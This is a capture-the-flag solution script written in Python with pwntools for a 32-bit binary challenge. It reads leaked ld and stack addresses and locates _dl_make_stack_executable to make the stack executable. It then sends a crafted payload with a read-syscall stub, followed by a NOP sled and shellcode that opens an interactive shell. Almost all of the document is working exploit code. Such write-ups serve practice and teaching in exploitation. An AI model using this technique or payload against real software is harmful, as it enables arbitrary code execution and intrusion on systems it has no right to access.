Script to solve the challenge

```py
#!/usr/bin/env python3

from pwn import *

exe = ELF("./a.out")
ld = ELF("./ld-linux.so.2")

context.binary = exe
context.terminal = "alacritty -e".split()


def conn():
    if args.REMOTE:
        io = remote("0", 1337)
    else:
        if args.GDB:
            io = gdb.debug([exe.path], aslr=False, api=False, gdbscript="""
            set follow-fork-mode parent
            """)
        else:
            io = process([exe.path])
            #gdb.attach(io)
    return io


def main():
    io = conn()
    io.recv(8)
    ld_leak = u32(io.recv(4))
    info(f'{ld_leak = :#x}')
    ld.address = ld_leak-0x36a60
    info(f'{ld.address = :#x}')
    stack_leak = u32(io.recv(4))
    info(f'{stack_leak = :#x}')
    da_shellcode = stack_leak-0x1c
    info(f'{da_shellcode = :#x}')

    dl_make_stack_exe = ld.address + 0x4c90

    shellcode = asm("""
    nop
    inc eax
    inc eax
    inc eax
    xor ebx, ebx
    mov edx, ecx
    mov ecx, esp
    int 0x80
    """)
    payload = p32(dl_make_stack_exe) + p32(da_shellcode+0x10) + p32(da_shellcode+12) + p32(da_shellcode+4) + shellcode
    io.send(payload)

    import time
    time.sleep(1)
    io.send(b"\x90" * 0x100 + asm(shellcraft.i386.sh()))

    io.interactive()


if __name__ == "__main__":
    main()
```